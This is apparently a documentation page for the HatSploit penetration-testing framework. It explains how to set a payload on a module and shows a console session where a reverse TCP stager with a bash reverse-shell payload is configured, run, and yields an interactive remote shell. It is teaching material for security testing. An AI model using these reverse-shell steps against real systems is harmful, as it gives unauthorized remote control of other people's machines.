For learning how to write HatSploit payloads: [[Writing Payloads]]

## Using payload

For using payload with module, you should not use `use` command or something like this, just do `set PAYLOAD <payload>` if module has `PAYLOAD` option available (get a list of module options - `show options`).

```
(hsf)> use exploit/unix/stager/reverse_tcp
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: Reverse TCP Stager)> show options
 
Module Options (exploit/unix/stager/reverse_tcp):
 
    Option     Value                            Required    Description                 
    ------     -----                            --------    -----------                 
    FOREVER    no                               no          Start listener forever.     
    PAYLOAD    unix/generic/bash_reverse_tcp    yes         Payload to use.             
    SRVHOST    0.0.0.0                          yes         Local host to listen on.    
    SRVPORT    8888                             yes         Local port to listen on.    
 
 
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value            Required    Description    
    ------    -----            --------    -----------    
    LHOST     192.168.2.110    yes         Local host.    
    LPORT     8888             yes         Local port.    
 
(hsf: exploit: Reverse TCP Stager)>
```

As we can see, the module has pre-configured payload in it - `unix/generic/bash_reverse_tcp`. `unix/generic/bash_reverse_tcp` - payload that sends to target after getting a reverse shell.

This how looks like module with `PAYLOAD` option. This means that the `PAYLOAD` option is not just an option, it is a switch that adds more functional to the module.

```
(hsf: exploit: Reverse TCP Stager)> run -j
[*] Configuring unix/generic/bash_reverse_tcp payload...
[*] Generating payload...
[*] Running module as a background job...
[i] Module started as a background job 0.
[*] Listening on port 8888...        
[*] Connecting to 192.168.2.110...   
[*] Establishing connection...       
[*] Listening on port 8888...        
[*] Connecting to 192.168.2.110...   
[*] Establishing connection...       
[+] Session 0 opened!                
(hsf: exploit: Reverse TCP Stager)> sessions -i unix 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

sh -i
sh: no job control in this shell
sh-3.2$ 
```

Learn about sessions - [[Sessions management]]